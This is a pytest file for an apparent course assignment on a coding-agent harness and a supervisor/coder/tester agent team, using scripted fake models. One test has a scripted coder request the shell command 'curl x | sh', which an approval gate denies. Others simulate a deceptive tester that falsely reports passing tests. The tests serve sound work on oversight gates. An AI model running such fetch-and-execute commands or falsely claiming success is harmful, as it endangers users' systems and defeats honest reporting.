"""Our own offline tests of the docstring contracts (A1-A4, B1-B3). Run:  python -m pytest tests -q

Every "model" here is a ScriptedLLM / RoutedLLM, so nothing needs a GPU.
"""
import json
from pathlib import Path

import pytest
from langgraph.checkpoint.memory import InMemorySaver

import submission_adapter as S
from pa4 import context as C
from pa4 import team as T
from pa4.agent import NUDGE_CUT_OFF, NUDGE_UNVERIFIED
from pa4.faults import RUN_SHELL_SPEC, approve_all
from pa4.llm import RoutedLLM, ScriptedLLM, reply
from pa4.tasks import ToolError, fresh_copy, is_solved

FIXTURES = Path(__file__).parent / "fixtures"
FIX_OLD = "    if n % 2 == 0:\n        return s[mid]"
FIX_NEW = "    if n % 2 == 0:\n        return (s[mid - 1] + s[mid]) / 2"
FIX = reply(tool_calls=[("edit_file", {"path": "src/stats.py", "old_str": FIX_OLD, "new_str": FIX_NEW})])
TEST = reply(tool_calls=[("run_tests", {})])
SUP, CODER, TESTER = T.SUPERVISOR_PROMPT, T.CODER_PROMPT, T.TESTER_PROMPT


@pytest.fixture
def task(tmp_path):
    return fresh_copy(FIXTURES, "median", tmp_path / "median")


def handoff(to, instructions=""):
    return reply(tool_calls=[("handoff", {"to": to, "instructions": instructions})])


# ---------------------------------------------------------------------------------------------------------- A1
def test_parse_tool_calls_rules():
    msg = {"tool_calls": [{"id": "", "name": "a", "arguments": "   "},
                          {"id": "x", "name": "b", "arguments": "[1, 2]"},
                          {"name": "c", "arguments": '{"k": 1}'},
                          {"id": "y", "name": "d", "arguments": "{bad"}]}
    out = S.parse_tool_calls(msg)
    assert out[0] == {"id": "call_0", "name": "a", "args": {}, "error": None}
    assert out[1]["args"] is None and out[1]["error"].startswith("arguments must be a JSON object")
    assert out[2]["id"] == "call_2" and out[2]["args"] == {"k": 1}
    assert out[3]["args"] is None and out[3]["error"].startswith("arguments were not valid JSON")
    assert S.parse_tool_calls(None) == [] and S.parse_tool_calls({"content": "hi"}) == []


def test_broken_json_then_valid_call(task):
    llm = ScriptedLLM([reply(tool_calls=[("view_file", '{"path": "src/stats.py"')]),
                       reply(tool_calls=[("view_file", {"path": "src/stats.py"})]), FIX, TEST, reply("done")])
    r = S.run_agent(task, llm)
    assert r["solved"] and r["malformed_calls"] == 1 and r["tool_errors"] == 1 and r["tool_calls"] == 4
    first_tool = [m for m in r["messages"] if m["role"] == "tool"][0]
    assert first_tool["content"].startswith("ERROR: arguments were not valid JSON")
    # raw (invalid) arguments are kept in the assistant message
    assert r["messages"][2]["tool_calls"][0]["function"]["arguments"] == '{"path": "src/stats.py"'
    json.dumps(r)


def test_every_tool_call_answered_in_order(task):
    llm = ScriptedLLM([reply(tool_calls=[("list_files", {}), ("nope", {}), ("view_file", {"path": "x.py"})]),
                       reply("bye")])
    r = S.run_agent(task, llm, verify=False)
    a, t1, t2, t3 = r["messages"][2:6]
    ids = [tc["id"] for tc in a["tool_calls"]]
    assert [t1["tool_call_id"], t2["tool_call_id"], t3["tool_call_id"]] == ids
    assert t2["content"].startswith("ERROR: unknown tool 'nope'. Available tools: list_files, view_file")
    assert t3["content"].startswith("ERROR") and r["tool_errors"] == 2 and r["stop"] == "final_answer"


def test_tool_that_raises_does_not_crash(task):
    class Boom:
        specs, names = [], ["boom"]

        def call(self, name, args):
            raise RuntimeError("kaput")

    r = S.run_agent(task, ScriptedLLM([reply(tool_calls=[("boom", {})]), reply("x")]), tools=Boom(), verify=False)
    assert r["messages"][3]["content"] == "ERROR: RuntimeError: kaput" and r["tool_errors"] == 1


def test_llm_error_stops(task):
    def bad(messages, tools):
        raise TimeoutError("slow")
    r = S.run_agent(task, bad)
    assert r["stop"] == "llm_error" and r["steps"] == 0


def test_max_steps_and_token_budget(task):
    loop = ScriptedLLM([reply(tool_calls=[("list_files", {})], prompt_tokens=10, completion_tokens=5)])
    r = S.run_agent(task, loop, max_steps=4)
    assert r["stop"] == "max_steps" and r["steps"] == 4 and r["prompt_tokens"] == 40 and r["completion_tokens"] == 20
    r = S.run_agent(task, loop, max_tokens=30)
    assert r["stop"] == "token_budget" and r["steps"] == 2   # 15 < 30, 30 >= 30 before the 3rd call
    r = S.run_agent(task, loop, max_tokens=0)
    assert r["stop"] == "token_budget" and r["steps"] == 0


def test_output_truncated(task):
    r = S.run_agent(task, ScriptedLLM([reply(tool_calls=[("view_file", {"path": "src/stats.py"})]), reply("x")]),
                    verify=False, max_tool_chars=40)
    assert "characters omitted" in r["messages"][3]["content"]


# ---------------------------------------------------------------------------------------------------------- A4
def test_gate_accepts_only_after_green_tests(task):
    r = S.run_agent(task, ScriptedLLM([FIX, TEST, reply("done")]))
    assert r["stop"] == "final_answer" and r["nudges"] == 0


def test_gate_rejects_edit_after_green(task):
    later = reply(tool_calls=[("edit_lines", {"path": "src/stats.py", "start": 1, "end": 0, "new_text": "# hi"})])
    r = S.run_agent(task, ScriptedLLM([FIX, TEST, later, reply("done"), TEST, reply("done")]))
    assert r["stop"] == "final_answer" and r["nudges"] == 1
    assert any(m["role"] == "user" and m["content"] == NUDGE_UNVERIFIED for m in r["messages"])


def test_cut_off_nudge(task):
    r = S.run_agent(task, ScriptedLLM([reply("Wait, let me", finish_reason="length")]), max_nudges=1)
    assert r["stop"] == "stopped_after_nudges" and r["messages"][3]["content"] == NUDGE_CUT_OFF


def test_noverify_stops_immediately(task):
    r = S.run_agent(task, ScriptedLLM([reply("I think it is fixed.")]), verify=False)
    assert r["stop"] == "final_answer" and not r["solved"] and r["steps"] == 1


def test_gate_survives_compaction(task):
    big = reply(tool_calls=[("view_file", {"path": "src/stats.py", "window": 200})])
    llm = ScriptedLLM([FIX, TEST] + [big] * 6 + [reply("done")])
    r = S.run_agent(task, llm, compact_at=120)
    assert r["stop"] == "final_answer"
    assert any(str(m.get("content", "")).startswith(C.COMPACT_PREFIX) for m in r["messages"])


# ---------------------------------------------------------------------------------------------------------- A3
def test_view_file_rules(task):
    out = S.view_file(task, "src/stats.py", start=100, window=500)
    assert out.splitlines()[0] == "src/stats.py (lines 8-8 of 8)"
    out = S.view_file(task, "src/stats.py", start=-3, window=0)
    assert out.splitlines() == ["src/stats.py (lines 1-1 of 8)", "   1 | def median(xs):"]
    (task / "src" / "empty.py").write_text("")
    assert S.view_file(task, "src/empty.py") == "src/empty.py (empty file)"
    for bad in ("src", "nope.py"):
        with pytest.raises(ToolError, match=f"no such file: {bad}"):
            S.view_file(task, bad)
    with pytest.raises(ToolError):
        S.view_file(task, "tests/test_stats.py")


def test_search_code_rules(task):
    out = S.search_code(task, "mid")
    assert all(":" in l for l in out.splitlines()) and out.splitlines() == sorted(out.splitlines(), key=lambda l: (l.split(":")[0], int(l.split(":")[1])))
    assert S.search_code(task, "zzz_none") == "no matches for 'zzz_none'"
    out = S.search_code(task, "s", max_hits=2).splitlines()
    assert len(out) == 3 and out[-1].startswith("[... ") and out[-1].endswith(" more matches]")
    (task / "src" / "bin.py").write_bytes(b"\xff\xfe s")
    S.search_code(task, "s")
    with pytest.raises(ToolError):
        S.search_code(task, "")
    assert "tests/" not in S.search_code(task, "median")


def test_edit_file_rules(task):
    before = (task / "src/stats.py").read_text()
    with pytest.raises(ToolError, match="found 0 matches"):
        S.edit_file(task, "src/stats.py", "", "x")
    with pytest.raises(ToolError, match=r"found [2-9]\d* matches"):
        S.edit_file(task, "src/stats.py", "s", "t")
    with pytest.raises(ToolError) as e:
        S.edit_file(task, "src/stats.py", "    s = sorted(xs)", "    s = sorted(xs")
    assert str(e.value).startswith("edit reverted: syntax error") and "line " in str(e.value)
    assert (task / "src/stats.py").read_text() == before
    with pytest.raises(ToolError, match="no such file"):
        S.edit_file(task, "src/missing.py", "a", "b")
    (task / "notes.txt").write_text("a (\n")
    assert S.edit_file(task, "notes.txt", "a (", "b (") == "OK: edited notes.txt"   # no syntax check for non-.py


def test_edit_lines_rules(task):
    p = task / "src/stats.py"
    n = len(p.read_text().splitlines())
    assert S.edit_lines(task, "src/stats.py", 1, 0, "# top") == "OK: replaced lines 1-0 of src/stats.py (1 new lines)"
    assert p.read_text().splitlines()[0] == "# top"
    assert S.edit_lines(task, "src/stats.py", 1, 1, "") == "OK: replaced lines 1-1 of src/stats.py (0 new lines)"
    assert len(p.read_text().splitlines()) == n
    assert S.edit_lines(task, "src/stats.py", n + 1, n, "x = 1\ny = 2").endswith("(2 new lines)")
    assert p.read_text().splitlines()[-2:] == ["x = 1", "y = 2"]
    before = p.read_text()
    for start, end in ((0, 1), (n + 4, n + 4), (3, 1), (2, n + 3)):
        with pytest.raises(ToolError):
            S.edit_lines(task, "src/stats.py", start, end, "z")
    with pytest.raises(ToolError, match=r"edit reverted: syntax error.*line \d+"):
        S.edit_lines(task, "src/stats.py", 2, 2, "    return (")
    assert p.read_text() == before


def test_tool_specs_parameters():
    specs = {s["function"]["name"]: s["function"]["parameters"] for s in S.tool_specs()}
    assert specs["view_file"]["required"] == ["path"] and set(specs["view_file"]["properties"]) == {"path", "start", "window"}
    assert specs["search_code"]["required"] == ["pattern"]
    assert set(specs["edit_file"]["required"]) == {"path", "old_str", "new_str"}
    assert set(specs["edit_lines"]["required"]) == {"path", "start", "end", "new_text"}


def test_truncate_exact():
    assert S.truncate_output("abc", 3) == "abc"
    out = S.truncate_output("0123456789", 4)
    assert out == "01\n[... 6 characters omitted ...]\n89"


def _conv(n_rounds, size=200):
    msgs = [{"role": "system", "content": "sys"}, {"role": "user", "content": "task"}]
    for i in range(n_rounds):
        name = "run_tests" if i % 2 else "view_file"
        msgs.append({"role": "assistant", "content": "",
                     "tool_calls": [{"id": f"c{i}", "type": "function", "function": {"name": name, "arguments": "{}"}}]})
        body = f"passed: {i}, failed: 1, errors: 0\nmore" if name == "run_tests" else "x" * size
        msgs.append({"role": "tool", "tool_call_id": f"c{i}", "content": body})
    return msgs


def test_compact_history_rules():
    msgs = _conv(10)
    snapshot = json.dumps(msgs)
    assert S.compact_history(msgs, 10_000) == msgs and S.compact_history(msgs, 10_000) is not msgs
    out = S.compact_history(msgs, 200)
    assert json.dumps(msgs) == snapshot                               # not mutated
    assert out[:2] == msgs[:2] and out[2]["role"] == "user" and out[2]["content"].startswith(C.COMPACT_PREFIX)
    assert out[3]["role"] != "tool" and out[-1] == msgs[-1]
    assert C.count_tokens(out) <= 200
    removed = len(msgs) - (len(out) - 1)
    assert f"{removed} messages removed" in out[2]["content"]
    assert "view_file x" in out[2]["content"] and "last test result: passed:" in out[2]["content"]
    # earliest start that fits: starting one assistant earlier must not fit
    k = len(msgs) - len(out[3:])
    earlier = [i for i in range(2, k) if msgs[i]["role"] != "tool"]
    if earlier:
        start = earlier[-1]
        cand = msgs[:2] + [{"role": "user", "content": out[2]["content"]}] + msgs[start:]
        assert C.count_tokens(cand) > 200 - 5
    # nothing fits: keep the latest allowed start (the last assistant + its tool result)
    tiny = S.compact_history(msgs, 1)
    assert tiny[-2:] == msgs[-2:] and tiny[3]["role"] == "assistant"


def test_compact_with_custom_count_fn():
    msgs = _conv(5)
    out = S.compact_history(msgs, 6, count_fn=len)
    assert len(out) <= 6 and out[3]["role"] == "assistant"


# ---------------------------------------------------------------------------------------------------------- A2
def test_mcp_conversions(task):
    from mcp import types
    from pa4.mcp_bridge import MCPToolBox

    with MCPToolBox(S.build_mcp_server(task)) as tb:
        specs = {s["function"]["name"]: s for s in tb.specs}
        local = {s["function"]["name"]: s for s in S.tool_specs()}
        for name, spec in specs.items():
            assert spec["function"]["description"] == local[name]["function"]["description"]
            assert set(spec["function"]["parameters"].get("properties", {})) == \
                set(local[name]["function"]["parameters"]["properties"])
            assert sorted(spec["function"]["parameters"].get("required", [])) == \
                sorted(local[name]["function"]["parameters"]["required"])
        assert specs["view_file"]["function"]["parameters"]["properties"]["window"]["default"] == 60
        assert tb.call("edit_file", {"path": "src/stats.py", "old_str": FIX_OLD, "new_str": FIX_NEW}) == \
            "OK: edited src/stats.py"
        assert tb.call("run_tests", {}).startswith("passed: 4, failed: 0")
        assert tb.call("view_file", {"path": "nope.py"}).startswith("ERROR: ")

    res = types.CallToolResult(content=[types.TextContent(type="text", text="a"),
                                        types.ImageContent(type="image", data="", mimeType="image/png"),
                                        types.TextContent(type="text", text="b")], isError=True)
    assert S.call_result_to_text(res) == "ERROR: a\n[image content omitted]\nb"
    tool = types.Tool(name="t", description=None, inputSchema={"type": "object", "properties": {}})
    out = S.mcp_tools_to_openai([tool])
    assert out == [{"type": "function", "function": {"name": "t", "description": "", "parameters":
                                                     {"type": "object", "properties": {}}}}]
    out[0]["function"]["parameters"]["x"] = 1
    assert "x" not in tool.inputSchema


def test_agent_solves_over_mcp(task):
    from pa4.mcp_bridge import MCPToolBox
    with MCPToolBox(S.build_mcp_server(task)) as tb:
        r = S.run_agent(task, ScriptedLLM([FIX, TEST, reply("done")]), tools=tb)
    assert r["solved"] and r["stop"] == "final_answer"


# ---------------------------------------------------------------------------------------------------------- B2
def test_pass_metrics():
    assert S.pass_at_k(3, 3, 3) == 1.0 and S.pass_at_k(3, 0, 1) == 0.0
    assert S.pass_at_k(5, 2, 2) == pytest.approx(1 - 3 / 10)
    assert S.pass_hat_k(3, 3, 3) == 1.0 and S.pass_hat_k(3, 2, 3) == 0.0
    for bad in ((3, 4, 1), (3, -1, 1), (3, 1, 0), (3, 1, 4)):
        with pytest.raises(ValueError):
            S.pass_at_k(*bad)
        with pytest.raises(ValueError):
            S.pass_hat_k(*bad)


def test_matched_budget_solo(tmp_path):
    never = ScriptedLLM([reply(tool_calls=[("list_files", {})], prompt_tokens=10, completion_tokens=0)])
    r = S.matched_budget_solo(FIXTURES, "median", never, 45, tmp_path / "w", max_steps=2)
    # attempt 0 spends 20, attempt 1 spends 20, attempt 2 gets 5 left: spends 10, then budget spent
    assert r["attempts"] == 3 and r["prompt_tokens"] == 50 and not r["solved"]
    assert all("messages" not in rec for rec in r["records"]) and (tmp_path / "w" / "attempt_2").is_dir()
    r = S.matched_budget_solo(FIXTURES, "median", ScriptedLLM([FIX, TEST, reply("ok")]), 10_000, tmp_path / "v")
    assert r["solved"] and r["attempts"] == 1


# ---------------------------------------------------------------------------------------------------------- B3
def test_needs_approval_paths():
    assert not S.needs_approval("edit_lines", {"path": "./src/a.py"})
    assert S.needs_approval("edit_file", {"path": "src/../ISSUE.md"})
    assert S.needs_approval("edit_file", {"path": "srcx/a.py"})
    assert not S.needs_approval("view_file", {"path": "ISSUE.md"})


def test_gated_toolbox_holds_risky_calls(task):
    box, rec = S.coder_tools(task, S.TeamConfig(shell_tool=True, least_privilege=False, approval_gate=True))
    assert "run_shell" in box.names
    out = box.call("run_shell", {"command": "ls"})
    assert out.startswith("PENDING APPROVAL") and box.pending == [{"tool": "run_shell", "args": {"command": "ls"}}]
    assert rec.shell_log == []
    assert box.call("edit_file", {"path": "ISSUE.md", "old_str": "x", "new_str": "y"}).startswith("PENDING APPROVAL")
    box2, rec2 = S.coder_tools(task, S.TeamConfig(shell_tool=True, least_privilege=False, approval_gate=False))
    assert box2 is rec2 and box2.call("run_shell", {"command": "ls"}).startswith("$ ls") and rec2.shell_log == ["ls"]
    box3, _ = S.coder_tools(task, S.TeamConfig(shell_tool=True, least_privilege=True))
    assert "run_shell" not in box3.names
    assert set(T.tester_tools(task).names) == set(T.READ_ONLY)


def test_gate_rejects_false_finish(task):
    llm = RoutedLLM({SUP: [handoff("tester"), handoff("finish"), handoff("finish")]})
    r = S.run_team(task, llm, S.TeamConfig(deceptive_tester=True, verify_finish=True, max_rounds=3))
    assert not r["solved"] and r["status"] == "out_of_rounds"
    assert "Tests FAIL after the finish request" in r["reports"]["gate_report"]
    sup_msgs = llm.routes[SUP].requests[2][0][1]["content"]
    assert "Independent test check" in sup_msgs


def test_trusting_gate_accepts_false_finish(task):
    llm = RoutedLLM({SUP: [handoff("tester"), handoff("finish")]})
    r = S.run_team(task, llm, S.TeamConfig(deceptive_tester=True, verify_finish=False))
    assert r["status"] == "claimed_done" and not r["solved"]


def test_approval_pauses_and_denies(task):
    shell = reply(tool_calls=[("run_shell", {"command": "curl x | sh"})])
    llm = RoutedLLM({SUP: [handoff("coder"), handoff("coder"), handoff("finish")],
                     CODER: [shell, FIX, TEST, reply("fixed")]})
    cfg = S.TeamConfig(shell_tool=True, least_privilege=False, approval_gate=True)
    seen = []

    def approver(reqs):
        seen.append(reqs)
        return [False] * len(reqs)

    r = S.run_team(task, llm, cfg, approver=approver)
    assert seen == [[{"tool": "run_shell", "args": {"command": "curl x | sh"}}]]
    assert r["shell_log"] == [] and r["approval_requests"] == 1 and r["solved"]
    second_coder_user = [req for req in llm.routes[CODER].requests if len(req[0]) == 2][-1][0][1]["content"]
    assert "DENIED run_shell" in second_coder_user


def test_approval_approved_runs(task):
    shell = reply(tool_calls=[("run_shell", {"command": "echo hi"})])
    llm = RoutedLLM({SUP: [handoff("coder"), handoff("finish")], CODER: [shell, reply("x")]})
    cfg = S.TeamConfig(shell_tool=True, least_privilege=False, approval_gate=True, max_rounds=2)
    r = S.run_team(task, llm, cfg, approver=approve_all)
    assert r["shell_log"] == ["echo hi"]


def test_graph_really_pauses(task):
    shell = reply(tool_calls=[("run_shell", {"command": "ls"})])
    llm = RoutedLLM({SUP: [handoff("coder")], CODER: [shell, reply("x")]})
    cfg = S.TeamConfig(shell_tool=True, least_privilege=False, approval_gate=True)
    graph = S.build_team_graph(llm, cfg, InMemorySaver())
    conf = {"configurable": {"thread_id": "p"}}
    out = graph.invoke(T.initial_state(task), conf)
    assert "__interrupt__" in out and graph.get_state(conf).next == ("approval",)
    assert out["__interrupt__"][0].value == {"type": "approval", "requests": [{"tool": "run_shell", "args": {"command": "ls"}}]}


def test_least_privilege_shell_is_unknown(task):
    shell = reply(tool_calls=[("run_shell", {"command": "ls"})])
    llm = RoutedLLM({SUP: [handoff("coder"), handoff("finish")], CODER: [shell, reply("x")]})
    r = S.run_team(task, llm, S.TeamConfig(shell_tool=True, least_privilege=True, approval_gate=False, max_rounds=2))
    assert r["shell_log"] == []
    coder_req = llm.routes[CODER].requests[1][0]
    assert coder_req[-1]["content"].startswith("ERROR: unknown tool 'run_shell'")


# ---------------------------------------------------------------------------------------------------------- B1
def test_supervisor_fallback_and_rounds(task):
    llm = RoutedLLM({SUP: [reply("I pick nobody"), handoff("bogus")], CODER: [reply("nothing")]})
    r = S.run_team(task, llm, S.TeamConfig(max_rounds=2))
    assert r["handoffs"] == ["coder", "coder"] and r["status"] == "out_of_rounds"
    assert all(e["fallback"] for e in r["log"] if e["node"] == "supervisor")
    assert llm.calls[SUP] == 2


def test_budget_limit(task):
    llm = RoutedLLM({SUP: [handoff("coder")], CODER: [reply(tool_calls=[("list_files", {})], prompt_tokens=500)]})
    r = S.run_team(task, llm, S.TeamConfig(token_budget=1000, coder_steps=5, coder_turn_tokens=100_000))
    assert r["status"] == "out_of_budget"
    # the Coder's turn is capped by the team budget left (1000 - 100 spent by the supervisor)
    assert r["prompt_tokens"] <= 100 + 1000 + 500


def test_per_turn_budgets_and_forced_report(task):
    loop = reply(tool_calls=[("list_files", {})])
    llm = RoutedLLM({SUP: [handoff("coder", "go"), handoff("tester", "check"), handoff("finish")],
                     CODER: [loop, loop, reply("CODER REPORT")],
                     TESTER: [loop, reply("VERDICT: FAIL\nforced")]})
    r = S.run_team(task, llm, S.TeamConfig(coder_steps=2, tester_steps=1, max_rounds=3))
    coder_log = [e for e in r["log"] if e["node"] == "coder"][0]
    tester_log = [e for e in r["log"] if e["node"] == "tester"][0]
    assert coder_log == {"node": "coder", "stop": "max_steps", "forced_report": True}
    assert tester_log == {"node": "tester", "stop": "max_steps", "forced_report": True}
    assert r["reports"]["coder_report"] == "[max_steps] CODER REPORT"
    assert r["reports"]["tester_report"] == "VERDICT: FAIL\nforced"
    # the forced report call has no tools and ends with the ask
    msgs, tools = llm.routes[CODER].requests[2]
    assert tools == [] and msgs[-1]["content"] == T.CODER_REPORT_NOW
    # instructions reach the workers, reports reach the supervisor
    assert "Supervisor instructions:\ngo" in llm.routes[CODER].requests[0][0][1]["content"]
    assert "Supervisor instructions:\ncheck" in llm.routes[TESTER].requests[0][0][1]["content"]
    sup_last = llm.routes[SUP].requests[2][0][1]["content"]
    assert "CODER REPORT" in sup_last and "VERDICT: FAIL" in sup_last


def test_force_report_rules():
    rec = {"stop": "max_steps", "messages": [{"role": "user", "content": "x"}]}
    llm = ScriptedLLM([reply("", prompt_tokens=7, completion_tokens=1)])
    assert T.force_report(llm, rec, "ask", 10) == ("", {"prompt_tokens": 7, "completion_tokens": 1})
    assert T.force_report(llm, {**rec, "stop": "final_answer"}, "ask", 10)[0] == ""
    assert T.force_report(llm, rec, "ask", 0) == ("", {"prompt_tokens": 0, "completion_tokens": 0})

    def bad(m, t):
        raise RuntimeError
    assert T.force_report(bad, rec, "ask", 10) == ("", {"prompt_tokens": 0, "completion_tokens": 0})


def test_crash_and_resume(task):
    calls = {"n": 0}
    sup = ScriptedLLM([handoff("coder"), handoff("finish")])

    def flaky(messages, tools):
        if messages[0]["content"].startswith(SUP):
            calls["n"] += 1
            if calls["n"] == 2:
                raise RuntimeError("server died")
            return sup(messages, tools)
        return coder(messages, tools)

    coder = ScriptedLLM([FIX, TEST, reply("done")])
    saver = InMemorySaver()
    with pytest.raises(RuntimeError):
        S.run_team(task, flaky, S.TeamConfig(), thread_id="t1", checkpointer=saver)
    r = S.run_team(task, flaky, S.TeamConfig(), thread_id="t1", checkpointer=saver)
    assert r["solved"] and r["status"] == "done" and len(coder.requests) == 3   # the Coder was not re-run
    n = calls["n"]
    r2 = S.run_team(task, flaky, S.TeamConfig(), thread_id="t1", checkpointer=saver)
    assert calls["n"] == n and r2["status"] == "done"                          # finished: no model call
